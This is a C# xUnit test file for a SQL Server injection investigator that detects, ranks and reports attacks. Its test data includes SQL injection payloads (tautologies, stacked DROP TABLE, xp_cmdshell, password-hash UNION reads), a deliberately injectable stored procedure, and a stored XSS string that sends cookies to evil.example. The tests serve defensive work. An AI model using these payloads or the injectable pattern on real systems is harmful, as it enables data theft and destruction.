using Microsoft.AspNetCore.DataProtection;
using Microsoft.Data.SqlClient;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.Configuration;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Options;
using ReportScheduler.Data;
using ReportScheduler.Services;
using ReportScheduler.Services.Monitoring;
using ReportScheduler.Services.Monitoring.Audit;
using Xunit;

namespace ReportScheduler.Tests;

/// <summary>The ranking that keeps real findings on a re-run, and the pure rules behind the deep checks.</summary>
public class SecurityInvestigationDeepTests
{
    private static RuleHit Hit(string rule, Sev s) => new(rule, rule, s, "why", "snip");

    [Fact]
    public void An_injection_read_after_thousands_of_noisy_rows_is_still_reported_first()
    {
        // The bug: rows past the first 150 were dropped as they arrived, so a real injection read late (a busy server, or a re-run that also
        // found the first run's own queries) vanished. Now the worst rows are kept whatever order they come in.
        var f = new SecFinding();
        for (var i = 0; i < SecurityInvestigator.KeepRows + 500; i++)
            SecurityInvestigator.Add(f, Sev.High, new[] { "noise " + i }, "SELECT password_hash FROM sys.sql_logins", new[] { Hit("hashes", Sev.High) });
        SecurityInvestigator.Add(f, Sev.High, new[] { "the attack" }, "SELECT * FROM t WHERE a = '' OR '1'='1'", new[] { Hit("sqli-tautology", Sev.High) });
        SecurityInvestigator.Add(f, Sev.Low, new[] { "weak" });
        SecurityInvestigator.Order(f);

        Assert.Equal(SecurityInvestigator.KeepRows + 502, f.Count);
        Assert.Equal(150, f.Rows.Count);
        Assert.True(f.Truncated);
        Assert.Equal("the attack", f.Rows[0].Cells[0]);
        Assert.DoesNotContain(f.Rows, r => r.Cells[0] == "weak");
        Assert.Equal("High", f.Severity);
    }

    [Fact]
    public void Ranking_is_severity_then_injection_shape_then_evidence_and_keeps_read_order_on_ties()
    {
        var f = new SecFinding();
        SecurityInvestigator.Add(f, Sev.Medium, new[] { "a" }, null, new[] { Hit("dynamic", Sev.Medium) });
        SecurityInvestigator.Add(f, Sev.Critical, new[] { "b" }, null, new[] { Hit("cmdshell", Sev.Critical) });
        SecurityInvestigator.Add(f, Sev.High, new[] { "c" }, null, new[] { Hit("hashes", Sev.High) });
        SecurityInvestigator.Add(f, Sev.High, new[] { "d" }, null, new[] { Hit("sqli-union", Sev.High) });
        SecurityInvestigator.Add(f, Sev.High, new[] { "e" }, null, new[] { Hit("hashes", Sev.High) });
        SecurityInvestigator.Order(f);
        Assert.Equal(new[] { "b", "d", "c", "e", "a" }, f.Rows.Select(r => r.Cells[0]));
        Assert.False(f.Truncated);
    }

    [Fact]
    public void The_investigators_own_queries_are_recognised_with_or_without_the_parameter_list()
    {
        const string q = "SELECT name, CASE WHEN PWDCOMPARE(N'', password_hash) = 1 THEN 1 END FROM sys.sql_logins WHERE name NOT LIKE N'##%'";
        SecurityInvestigator.RememberOwn(q);
        Assert.True(SecurityInvestigator.IsOwn(q));
        Assert.True(SecurityInvestigator.IsOwn("(@from datetime2(7),@to datetime2(7))" + q.Replace(" FROM", "\n   FROM")));
        Assert.False(SecurityInvestigator.IsOwn(q + " OR 1=1"));
        Assert.False(SecurityInvestigator.IsOwn("(@from datetime2(7))SELECT 1; " + q));
    }

    [Fact]
    public void The_payload_scan_is_recognised_only_in_its_exact_generated_shape()
    {
        var sql = SuspicionRules.PayloadScanSql("dbo", "Cust]omer's", new[] { "Email", "No]te" }, 2000);
        Assert.StartsWith(SuspicionRules.PayloadMarker, sql);
        Assert.Contains("FROM [dbo].[Cust]]omer's]) x", sql);
        Assert.Contains("[No]]te]", sql);
        Assert.Contains("LIKE N'%xp[_]cmdshell%'", sql);
        Assert.Contains("LIKE N'%'' or ''1''=''1%'", sql);
        Assert.True(SuspicionRules.IsPayloadScan(sql));
        Assert.True(SecurityInvestigator.IsOwn(sql));
        // an attacker borrowing the marker gets nothing: any other statement in the text breaks the grammar
        Assert.False(SuspicionRules.IsPayloadScan(sql + "; EXEC xp_cmdshell 'whoami'"));
        // Query Store keeps the statement without the comment in front of it (the wbst_klrt_pr false incident, 2026-12-30)
        var bare = sql[(SuspicionRules.PayloadMarker.Length + 1)..];
        Assert.StartsWith(SuspicionRules.PayloadBodyStart, bare);
        Assert.True(SuspicionRules.IsPayloadScan(bare));
        Assert.True(SuspicionRules.IsPayloadScan("  " + bare));
        Assert.True(SecurityInvestigator.IsOwn(bare));
        Assert.False(SuspicionRules.IsPayloadScan(bare + "; EXEC xp_cmdshell 'whoami'"));
        Assert.False(SuspicionRules.IsPayloadScan(bare.Replace("SELECT TOP (2000)", "SELECT TOP (2000) (SELECT password_hash FROM sys.sql_logins),")));
        Assert.False(SuspicionRules.IsPayloadScan("SELECT COUNT_BIG(*), SUM(CASE WHEN (x.c0 LIKE N'%' OR '1'='1') THEN 1 ELSE 0 END) FROM dbo.Users x; DROP TABLE dbo.Users"));
        Assert.False(SuspicionRules.IsPayloadScan(SuspicionRules.PayloadMarker + " SELECT * FROM t WHERE a = '' OR '1'='1'"));
        Assert.False(SuspicionRules.IsPayloadScan(sql.Replace("SELECT TOP (2000)", "SELECT TOP (2000) (SELECT password_hash FROM sys.sql_logins),")));
        // the statement rules would otherwise flag it, which is why it must be recognised
        Assert.NotEmpty(SuspicionRules.ScanStatement(sql));
    }

    [Fact]
    public void A_payload_scan_cut_short_by_a_statement_source_is_still_recognised_as_ours()
    {
        // Plan cache and session text are read as LEFT(text, 8000). Before chunking, a wide table gave one scan far longer than that.
        var cols = Enumerable.Range(0, 40).Select(i => "Col'umn]" + i).ToList();
        var wide = SuspicionRules.PayloadScanSql("dbo", "Wide", cols, 2000);
        Assert.True(wide.Length > 30000);
        for (var n = SuspicionRules.TruncatedTextMin; n < wide.Length; n += 37) Assert.True(SuspicionRules.IsPayloadScan(wide[..n]), "cut at " + n);
        // seven columns: the cut falls in the FROM part (column list, then the table)
        var seven = SuspicionRules.PayloadScanSql("sales", "Or]ders", cols.Take(7).ToList(), 2000);
        var from = seven.IndexOf(" FROM (SELECT TOP", StringComparison.Ordinal);
        Assert.True(from > SuspicionRules.TruncatedTextMin);
        for (var n = from - 50; n <= seven.Length; n++) Assert.True(SuspicionRules.IsPayloadScan(seven[..n]), "cut at " + n + ": …" + seven[Math.Max(0, n - 30)..n]);
        // a short text is complete: it must match the whole grammar
        Assert.False(SuspicionRules.IsPayloadScan(wide[..3000]));
    }

    [Fact]
    public void Borrowing_the_scan_marker_does_not_hide_a_visible_attack()
    {
        var cols = Enumerable.Range(0, 40).Select(i => "c" + i).ToList();
        var wide = SuspicionRules.PayloadScanSql("dbo", "T", cols, 2000);
        var items = wide[..wide.IndexOf(", SUM(CASE WHEN", 5000, StringComparison.Ordinal)];
        foreach (var tail in new[] { "; EXEC xp_cmdshell 'whoami'", " UNION SELECT name, password_hash FROM sys.sql_logins", ", (SELECT password_hash FROM sys.sql_logins)", "' OR '1'='1" })
        {
            Assert.False(SuspicionRules.IsPayloadScan(items + tail), tail);
            Assert.False(SuspicionRules.IsPayloadScan((items + tail + new string(' ', 9000))[..8000]), tail);
        }
        // attack text inside the FROM part
        var seven = SuspicionRules.PayloadScanSql("dbo", "T", cols.Take(7).ToList(), 2000);
        var head = seven[..(seven.IndexOf(" FROM (SELECT TOP", StringComparison.Ordinal) + " FROM (SELECT TOP (2000) ".Length)];
        Assert.False(SuspicionRules.IsPayloadScan(head + "(SELECT password_hash FROM sys.sql_logins) AS c0"));
        Assert.False(SuspicionRules.IsPayloadScan(seven.Replace(") x", ") x; DROP TABLE dbo.T")));
    }

    [Fact]
    public void Payload_scans_are_split_so_every_statement_stays_whole_in_the_statement_sources()
    {
        var cols = Enumerable.Range(0, 40).Select(i => new string('n', 120) + i).ToList();
        var chunks = SuspicionRules.PayloadScanChunks("schema_" + new string('s', 100), "table_" + new string('t', 100), cols, 2000);
        Assert.True(chunks.Count > 1);
        Assert.Equal(cols, chunks.SelectMany(c => c).ToList());
        foreach (var c in chunks)
        {
            var sql = SuspicionRules.PayloadScanSql("schema_" + new string('s', 100), "table_" + new string('t', 100), c, 2000);
            Assert.True(sql.Length <= 8000, "length " + sql.Length);
            Assert.True(SuspicionRules.IsPayloadScan(sql));
        }
        Assert.Single(SuspicionRules.PayloadScanChunks("dbo", "t", new[] { "a" }, 10));
    }

    [Fact]
    public void The_review_query_reads_only_the_flagged_kinds()
    {
        var r = SuspicionRules.PayloadReviewSql("dbo", "T", "Note", new[] { "script" });
        Assert.StartsWith("SELECT TOP (100) * FROM [dbo].[T]", r);
        Assert.Contains("<script", r);
        Assert.DoesNotContain("union select", r);
    }

    [Theory]
    [InlineData("SET @sql = N'SELECT * FROM t WHERE n = ''' + @name + N''''; EXEC(@sql);", "@name")]
    [InlineData("SET @sql = N'SELECT * FROM t ORDER BY ' + @sort; EXEC sp_executesql @sql;", "@sort")]
    [InlineData("SET @sql = @where + N' AND 1 = 1'; EXEC (@sql)", "@where")]
    [InlineData("SET @sql = CONCAT(N'SELECT * FROM t WHERE c = ''', @filter, N''''); EXEC(@sql);", "@filter")]
    [InlineData("SET @sql = N'SELECT ' + LTRIM(@cols) + N' FROM t'; EXECUTE(@sql);", "@cols")]
    public void A_text_parameter_glued_into_dynamic_sql_is_an_entry_point(string body, string param) =>
        Assert.Contains(SuspicionRules.InjectableParameters(body, new[] { "@name", "@sort", "@where", "@filter", "@cols" }), p => p.Param == param);

    [Theory]
    [InlineData("SET @sql = N'SELECT * FROM ' + QUOTENAME(@name); EXEC(@sql);")]                                   // quoted object name
    [InlineData("SET @sql = N'SELECT * FROM t WHERE n = @p'; EXEC sp_executesql @sql, N'@p nvarchar(50)', @p = @name;")]   // a real parameter
    [InlineData("SET @msg = N'Hello ' + @name; SELECT @msg;")]                                                     // no dynamic SQL at all
    [InlineData("-- SET @sql = N'x' + @name\nEXEC(@sql);")]                                                         // only in a comment
    [InlineData("SET @sql = N'SELECT ' + @nameX; EXEC(@sql);")]                                                     // a different variable
    [InlineData("SET @sql = N'SELECT * FROM t WHERE n = ''' + REPLACE(@name, '''', '''''') + ''''; EXEC(@sql);")]    // quotes escaped
    public void Safe_or_unrelated_code_is_not_flagged(string body) =>
        Assert.Empty(SuspicionRules.InjectableParameters(body, new[] { "@name" }));

    [Fact]
    public void Probe_errors_scale_with_how_often_they_happen()
    {
        Assert.Equal(Sev.High, SuspicionRules.ProbeSeverity(105, 1));
        Assert.Equal(Sev.Critical, SuspicionRules.ProbeSeverity(105, 40));
        Assert.Equal(Sev.High, SuspicionRules.ProbeSeverity(108, 3));
        Assert.Equal(Sev.Medium, SuspicionRules.ProbeSeverity(245, 2));
        Assert.Equal(Sev.High, SuspicionRules.ProbeSeverity(245, 12));
        Assert.Equal(Sev.Low, SuspicionRules.ProbeSeverity(102, 3));
        Assert.Equal(Sev.Medium, SuspicionRules.ProbeSeverity(102, 30));
        Assert.Equal(Sev.Info, SuspicionRules.ProbeSeverity(1205, 500));   // a deadlock is not an injection
    }

    [Theory]
    [InlineData(true, 0, "SELECT", Sev.High)]
    [InlineData(true, 3, "EXECUTE", Sev.High)]
    [InlineData(true, 0, "ALTER", Sev.Critical)]
    [InlineData(true, 1, "SELECT", Sev.Low)]
    [InlineData(true, 1, "DELETE", Sev.Medium)]
    [InlineData(true, 1, "CONTROL", Sev.High)]
    [InlineData(false, 4, "IMPERSONATE", Sev.High)]
    [InlineData(false, 0, "CONTROL", Sev.High)]
    [InlineData(false, 1, "CONTROL", Sev.Medium)]
    [InlineData(false, 0, "ALTER ANY USER", Sev.Medium)]
    [InlineData(false, 0, "UNMASK", Sev.Low)]
    public void Database_grants_are_rated(bool everyone, int cls, string perm, Sev expected) =>
        Assert.Equal(expected, SecurityInvestigator.DbGrant(everyone, cls, perm).Item1);
}


/// <summary>The pieces of an injection incident a DBA hands to the application team.</summary>
public class InjectionForensicsTests
{
    private const string Attack = "SELECT Id, Email FROM dbo.Customers WHERE Email = N'x' OR '1'='1' AND Active = 1";

    // Setup scripts (Hangfire's schema install, this app's bootstrapper) became "Critical incidents" in QA: a literal at the end
    // of a line followed by a comment or a statement on the next line, and "AND object_id = OBJECT_ID(" read as x = x.
    [Theory]
    [InlineData("EXEC @r = sp_getapplock @Resource = 'HangFire:SchemaLock', @LockMode = 'Exclusive'\n\n-- Create the database schema\nIF 1 = 0 PRINT 'x';")]
    [InlineData("    PRINT 'Database schema [HangFire] already exists';\n    \nDECLARE @SCHEMA_ID int;")]
    [InlineData("IF NOT EXISTS (SELECT 1 FROM sys.indexes WHERE name = 'UX_Name' AND object_id = OBJECT_ID('rpt.T'))\r\n    CREATE UNIQUE INDEX UX_Name ON rpt.T (Name);")]
    public void Ordinary_setup_scripts_are_not_injection(string sql)
        => Assert.DoesNotContain(SuspicionRules.ScanStatement(sql), h => h.Rule.StartsWith("sqli-", StringComparison.Ordinal));

    [Theory]
    [InlineData("SELECT * FROM Users WHERE name = 'x'; DROP TABLE Users--'", "sqli-stacked")]
    [InlineData("SELECT * FROM Users WHERE name = 'admin'--' AND pwd = 'x'", "sqli-comment")]
    [InlineData("SELECT * FROM Users WHERE id = 5 OR 1=1", "sqli-tautology")]
    [InlineData("SELECT * FROM Users WHERE name = 'a' OR 'x'='x'", "sqli-tautology")]
    public void Injections_on_one_line_are_still_found(string sql, string rule)
        => Assert.Contains(SuspicionRules.ScanStatement(sql), h => h.Rule == rule);

    [Fact]
    public void The_injection_starts_at_the_quote_that_closed_the_applications_string()
    {
        var hits = SuspicionRules.ScanStatement(Attack);
        var at = InjectionForensics.StartOf(Attack, hits);
        Assert.Equal(Attack.IndexOf("' OR", StringComparison.Ordinal), at);
        var (app, payload) = InjectionForensics.Split(Attack, at);
        Assert.Equal("SELECT Id, Email FROM dbo.Customers WHERE Email = N'x", app);
        Assert.StartsWith("' OR '1'='1'", payload);
        Assert.Equal("FROM dbo.Customers WHERE Email", InjectionForensics.SearchHint(app));   // the code builds the literal around a variable
    }

    [Fact]
    public void A_stacked_statement_starts_at_its_quote_and_its_tables_are_marked_written()
    {
        const string sql = "SELECT * FROM dbo.Orders WHERE Code = 'A1';DROP TABLE dbo.Payments;--'";
        var hits = SuspicionRules.ScanStatement(sql);
        Assert.Equal(sql.IndexOf("';DROP", StringComparison.Ordinal), InjectionForensics.StartOf(sql, hits));
        var t = InjectionForensics.Tables(sql);
        Assert.Contains(t, x => x.Name == "dbo.Orders" && !x.Written);
        Assert.Contains(t, x => x.Name == "dbo.Payments" && x.Written);
        Assert.Contains("Stacked queries (second statement after the quote)", InjectionForensics.Techniques(hits));
    }

    [Fact]
    public void Tables_leave_out_ctes_and_temp_tables_and_mark_the_system_catalog()
    {
        var t = InjectionForensics.Tables("WITH c AS (SELECT 1 AS a) SELECT * FROM c JOIN #tmp ON 1 = 1 UNION SELECT name, 1 FROM sys.tables");
        Assert.Single(t);
        Assert.True(t[0].System);
        Assert.Equal("sys.tables", t[0].Name);
    }

    [Fact]
    public void Text_that_does_not_parse_still_gives_its_tables()
    {
        var t = InjectionForensics.Tables("SELECT * FROM [Sales].[Orders] WHERE x = 1 UNION SELECT NULL, NULL FROM Users --");
        Assert.Contains(t, x => x.Name == "Sales.Orders");
    }

    [Theory]
    [InlineData("SELECT 1", "dbo.p", "procedure")]
    [InlineData("(@p nvarchar(10))SELECT * FROM t WHERE a = 'x' OR '1'='1'", null, "prepared")]
    [InlineData("SELECT * FROM t WHERE a = 'x' OR '1'='1'", null, "adhoc")]
    public void The_origin_says_how_the_statement_reached_the_server(string sql, string? proc, string kind) =>
        Assert.Equal(kind, InjectionForensics.OriginOf(sql, proc, "Shop").Kind);

    [Fact]
    public void The_incident_id_is_stable_for_the_same_statement()
    {
        Assert.Equal(InjectionForensics.IdOf("SELECT 1\n  FROM t"), InjectionForensics.IdOf("SELECT 1 FROM t"));
        Assert.NotEqual(InjectionForensics.IdOf("SELECT 1 FROM t"), InjectionForensics.IdOf("SELECT 2 FROM t"));
        Assert.Matches("^SQLI-[0-9A-F]{8}$", InjectionForensics.IdOf("x"));
    }

    [Fact]
    public void Sensitive_columns_are_recognised_by_name()
    {
        Assert.True(InjectionForensics.IsSensitive("PasswordHash"));
        Assert.True(InjectionForensics.IsSensitive("EmailAddress"));
        Assert.True(InjectionForensics.IsSensitive("CardNumber"));
        Assert.False(InjectionForensics.IsSensitive("ProductName"));
    }

    [Fact]
    public void The_report_names_the_sender_the_injected_text_and_the_actions()
    {
        var i = new SqliIncident
        {
            Id = "SQLI-0000ABCD", Severity = "Critical", Database = "Shop", Kind = "adhoc", Origin = "Ad hoc SQL sent by a client application.", Evidence = "Query Store",
            Execution = new SqliExecution { Runs = 3, Failed = 1, Aborted = 0, MaxRows = 5000, AvgRows = 1700, First = new DateTime(2026, 12, 17, 9, 10, 0), Last = new DateTime(2026, 12, 17, 9, 11, 0) },
            AppPart = "SELECT * FROM dbo.Customers WHERE Email = N'x", Payload = "' OR '1'='1'", SearchHint = "WHERE Email = N", StartsAt = 44,
            Techniques = new() { "Boolean-based (always-true condition)" },
            Tables = new() { new SqliTable { Name = "dbo.Customers", Rows = 5000, Sensitive = new() { "Email", "PasswordHash" } } },
            Sources = new() { new SqliSource { Match = "time", Host = "WEB01", Address = "10.1.2.3", Place = "App servers", Login = "znode_app", Program = "w3wp", Requests = 900 } },
        };
        i.Steps = InjectionForensics.Steps(i);
        var text = InjectionForensics.Report(i, "sql01", "Shop", new DateTime(2026, 12, 17, 10, 0, 0));
        Assert.Contains("SECURITY INCIDENT SQLI-0000ABCD [Critical]", text);
        Assert.Contains("Injected text     : ' OR '1'='1'", text);
        Assert.Contains("Search the code for: WHERE Email = N", text);
        Assert.Contains("host WEB01, address 10.1.2.3 (App servers), login znode_app, program w3wp, 900 requests", text);
        Assert.Contains("dbo.Customers, 5,000 rows, sensitive columns: Email, PasswordHash", text);
        Assert.Contains("2 succeeded, 1 failed with an error, returned up to 5,000 row(s)", InjectionForensics.ResultOf(i.Execution));
        Assert.Contains(i.Steps, s => s.Contains("treat what those tables hold as exposed"));
        Assert.Contains(i.Steps, s => s.Contains("busiest client of this database was WEB01"));
    }

    [Fact]
    public void Rule_severities_go_to_the_page_as_names_not_numbers()
    {
        var json = System.Text.Json.JsonSerializer.Serialize(new RuleHit("x", "x", Sev.Critical, "w", "s", 3), new System.Text.Json.JsonSerializerOptions(System.Text.Json.JsonSerializerDefaults.Web));
        Assert.Contains("\"severity\":\"Critical\"", json);
    }
}

/// <summary>
/// End to end on LocalDB: a scratch database with an injectable procedure, attack text in a table, guest enabled and a schema readable by
/// everyone; an injection statement is run and a failed error-based extraction leaves error 245. The investigation runs twice and must find all of it both times.
/// </summary>
[Collection("LocalDb")]
public sealed class SecurityInvestigatorLocalDbTests : IAsyncLifetime
{
    private readonly string _db = "VishAiSecInv_" + Guid.NewGuid().ToString("N")[..8];
    private string Cs => LocalDbAudit.Master + ";Initial Catalog=" + _db;
    private ServiceProvider? _services;
    private SecurityInvestigator _inv = null!;
    private MonitorTarget _target = null!;
    private SqlConnection? _held;

    private static async Task Exec(string cs, string sql)
    {
        await using var c = new SqlConnection(cs); await c.OpenAsync();
        await using var cmd = new SqlCommand(sql, c) { CommandTimeout = 120 };
        await cmd.ExecuteNonQueryAsync();
    }

    public async Task InitializeAsync()
    {
        if (!LocalDbAudit.Available) return;
        await Exec(LocalDbAudit.Master, $"CREATE DATABASE [{_db}]");
        await Exec(Cs, """
            CREATE TABLE dbo.Customers (Id int IDENTITY PRIMARY KEY, Email nvarchar(200) NOT NULL, Note nvarchar(max) NULL);
            INSERT dbo.Customers (Email, Note) SELECT TOP (300) CONCAT(N'user', ROW_NUMBER() OVER (ORDER BY (SELECT 1)), N'@example.com'), N'regular customer note' FROM sys.all_objects;
            INSERT dbo.Customers (Email, Note) VALUES (N'x'' OR ''1''=''1', N'tried a login bypass'), (N'eve@example.com', N'<script>document.location=''https://evil.example/?c=''+document.cookie</script>');
            """);
        await Exec(Cs, """
            CREATE PROCEDURE dbo.SearchCustomers @email nvarchar(200), @limit int AS
            BEGIN
                DECLARE @sql nvarchar(max) = N'SELECT TOP (' + CAST(@limit AS nvarchar(10)) + N') Id FROM dbo.Customers WHERE Email = ''' + @email + N'''';
                EXEC (@sql);
            END
            """);
        await Exec(Cs, "GRANT CONNECT TO guest; GRANT SELECT ON SCHEMA::dbo TO public;");
        // the attack: an always-true condition that ran, and an error-based extraction that failed with error 245 (the stolen value is in the error text)
        await Exec(Cs + ";Pooling=false", "SELECT Id FROM dbo.Customers WHERE Email = N'qa-sec-inv' OR '1'='1';");   // closed at once: no session remembers it
        // an attacker still connected: its last batch is an injection, so the incident can name the exact session
        _held = new SqlConnection(Cs + ";Pooling=false;Application Name=qa-attacker-tool"); await _held.OpenAsync();
        await using (var h = new SqlCommand("SELECT Id FROM dbo.Customers WHERE Email = N'qa-held' OR 'a'='a';", _held)) await (await h.ExecuteReaderAsync()).DisposeAsync();
        try { await Exec(Cs, "SELECT Id FROM dbo.Customers WHERE Id = 1 AND 1 = CONVERT(int, (SELECT TOP (1) Email FROM dbo.Customers ORDER BY Id));"); } catch (SqlException) { /* the point */ }

        var name = Guid.NewGuid().ToString();
        _services = new ServiceCollection().AddDbContext<AppDbContext>(o => o.UseInMemoryDatabase(name)).BuildServiceProvider();
        var cfg = new ConfigurationBuilder().AddInMemoryCollection(new Dictionary<string, string?> { ["ConnectionStrings:SchedulerDb"] = "Server=x;Database=y;" }).Build();
        var opt = Options.Create(new MonitorOptions());
        var targets = new MonitorTargets(_services.GetRequiredService<IServiceScopeFactory>(), new ConnectionProtector(new EphemeralDataProtectionProvider()), cfg, opt);
        // the connection history (Monitoring › Database traffic) shows a web server talking to the database at that time
        using (var scope = _services.CreateScope())
        {
            var app = scope.ServiceProvider.GetRequiredService<AppDbContext>();
            var now = DateTime.UtcNow; var bucket = new DateTime(now.Ticks - now.Ticks % TimeSpan.FromMinutes(5).Ticks, DateTimeKind.Utc);
            app.TrafficBuckets.Add(new ReportScheduler.Data.TrafficBucket { TargetId = 1, BucketUtc = bucket, DatabaseName = _db, ClientAddr = "10.1.2.3", HostName = "WEB01", ProgramName = "w3wp", LoginName = "znode_app", PacketsIn = 900, Sessions = 4, Samples = 1 });
            app.TrafficBuckets.Add(new ReportScheduler.Data.TrafficBucket { TargetId = 1, BucketUtc = bucket.AddHours(-3), DatabaseName = _db, ClientAddr = "10.9.9.9", HostName = "OLD", ProgramName = "x", LoginName = "y", PacketsIn = 5, Samples = 1 });
            await app.SaveChangesAsync();
        }
        _inv = new SecurityInvestigator(targets, new MonitorService(targets, opt), opt, _services.GetRequiredService<IServiceScopeFactory>());
        _target = new MonitorTarget(1, "LocalDB", "Test", new SqlConnectionStringBuilder(Cs), AllowChanges: false, IsBuiltIn: false);
    }

    public async Task DisposeAsync()
    {
        if (!LocalDbAudit.Available) return;
        if (_held is not null) await _held.DisposeAsync();
        SqlConnection.ClearAllPools();
        try { await Exec(LocalDbAudit.Master, $"ALTER DATABASE [{_db}] SET SINGLE_USER WITH ROLLBACK IMMEDIATE; DROP DATABASE [{_db}];"); } catch { /* best effort */ }
        _services?.Dispose();
    }

    private Task<SecReport> Run(bool scanData = true) =>
        _inv.RunAsync(_target, _db, DateTime.Now.AddHours(-1), DateTime.Now.AddMinutes(5), Array.Empty<string>(), CancellationToken.None, scanData: scanData);

    private static SecFinding F(SecReport r, string id) => Assert.Single(r.Findings, f => f.Id == id);

    [LocalDbFact]
    public async Task Running_the_investigation_again_still_finds_the_injection_and_never_its_own_queries()
    {
        var first = await Run();
        var second = await Run();
        foreach (var r in new[] { first, second })
        {
            var st = F(r, "statements");
            Assert.True(st.Checked, st.Message);
            Assert.True(st.Rows.Any(row => row.Script?.Contains("qa-sec-inv' OR '1'='1'") == true && row.Hits.Any(h => h.Rule == "sqli-tautology")),
                st.Message + " | rows: " + string.Join(" || ", st.Rows.Take(8).Select(x => string.Join(" ; ", x.Cells) + " :: " + x.Script?[..Math.Min(120, x.Script.Length)])));
            // the first run's catalog queries (password hashes, the payload scan's LIKE patterns) are not reported by the second
            Assert.DoesNotContain(r.Findings.Where(f => f.Id is "statements" or "statements-weak").SelectMany(f => f.Rows),
                row => row.Script is { } s && (s.Contains("PWDCOMPARE") || s.Contains(SuspicionRules.PayloadMarker)));
        }
        Assert.Contains("sent by VishAi itself skipped", F(second, "statements").Message);   // the first run's queries were seen and left out
        Assert.Equal(first.Verdict, second.Verdict);
    }

    [LocalDbFact]
    public async Task The_deep_checks_find_the_entry_point_the_stored_attack_text_the_errors_and_the_open_grants()
    {
        var r = await Run();

        var inj = F(r, "injectable");
        var proc = Assert.Single(inj.Rows, row => row.Cells[0].StartsWith("dbo.SearchCustomers"));
        Assert.Equal("@email", proc.Cells[1]);   // @limit is an int: CAST(@limit) cannot carry a quote

        var data = F(r, "data");
        Assert.True(data.Checked, data.Message);
        var email = Assert.Single(data.Rows, row => row.Cells[0] == "dbo.Customers" && row.Cells[1] == "Email");
        Assert.Equal("1", email.Cells[2]);
        var note = Assert.Single(data.Rows, row => row.Cells[0] == "dbo.Customers" && row.Cells[1] == "Note");
        Assert.Equal("1", note.Cells[3]);
        Assert.DoesNotContain(data.Rows.SelectMany(x => x.Cells), c => c.Contains("evil.example") || c.Contains("1'='1"));   // counts, never values
        Assert.Contains("SELECT TOP (100) * FROM [dbo].[Customers]", note.Script);

        var errors = F(r, "errors");
        Assert.True(errors.Checked, errors.Message);
        Assert.True(errors.Rows.Any(row => row.Cells[0] == "245"), errors.Message + " | " + string.Join(" || ", errors.Rows.Select(x => string.Join(" ; ", x.Cells))));

        var grants = F(r, "grants");
        Assert.Contains(grants.Rows, row => row.Cells[1] == "guest" && row.Cells[2] == "CONNECT");
        Assert.Contains(grants.Rows, row => row.Cells[1] == "public" && row.Cells[2] == "SELECT" && row.Cells[3] == "schema dbo" && row.Severity == "High");

        var sessions = F(r, "session-sql");
        Assert.True(sessions.Checked, sessions.Message);

        Assert.Contains(errors.Rows.First(x => x.Cells[0] == "245").Severity, new[] { "Medium", "High" });   // the ring buffer is server-wide: earlier test runs add to the count
        Assert.Contains(r.Timeline, t => t.Event == "Suspicious statement executed");
        Assert.DoesNotContain(r.Findings, f => f.Rows.Count > 150);
    }

    [LocalDbFact]
    public async Task Each_injection_becomes_an_incident_with_where_it_starts_who_sent_it_and_what_it_reached()
    {
        var r = await Run();
        var st = F(r, "statements");
        var row = st.Rows.First(x => x.Script?.Contains("qa-sec-inv") == true);
        var i = Assert.IsType<SqliIncident>(row.Incident);
        Assert.Matches("^SQLI-[0-9A-F]{8}$", i.Id);
        Assert.Equal("adhoc", i.Kind);
        Assert.Equal(row.Script!.IndexOf("' OR '1'='1'", StringComparison.Ordinal), i.StartsAt);
        Assert.StartsWith("' OR '1'='1'", i.Payload);
        var t = Assert.Single(i.Tables, x => x.Name == "dbo.Customers");
        Assert.Equal(302, t.Rows);
        Assert.Contains("Email", t.Sensitive);
        // nobody holds this statement any more: the clients connected then come from the traffic history (the 3-hour-old one does not)
        var web = Assert.Single(i.Sources);
        Assert.Equal(("time", "WEB01", "10.1.2.3"), (web.Match, web.Host, web.Address));
        Assert.Contains("WEB01", row.Cells[4]);
        Assert.Contains("Ad hoc SQL", i.Origin);
        Assert.Contains("SECURITY INCIDENT " + i.Id, i.ReportText);
        Assert.Contains("10.1.2.3", i.ReportText);

        // the attacker still connected is named exactly, in both statement findings
        var held = st.Rows.First(x => x.Script?.Contains("qa-held") == true).Incident!;
        Assert.Equal("exact", held.Sources[0].Match);
        Assert.Equal("qa-attacker-tool", held.Sources[0].Program);
        Assert.Contains("SENT BY session", st.Rows.First(x => x.Script?.Contains("qa-held") == true).Cells[4]);
        var live = F(r, "session-sql").Rows.First(x => x.Script?.Contains("qa-held") == true).Incident!;
        Assert.Equal(held.Id, live.Id);
    }

    [LocalDbFact]
    public async Task Without_the_deep_option_no_table_data_is_read()
    {
        var r = await Run(scanData: false);
        Assert.DoesNotContain(r.Findings, f => f.Id == "data");
        Assert.Contains(r.Findings, f => f.Id == "injectable");
    }
}
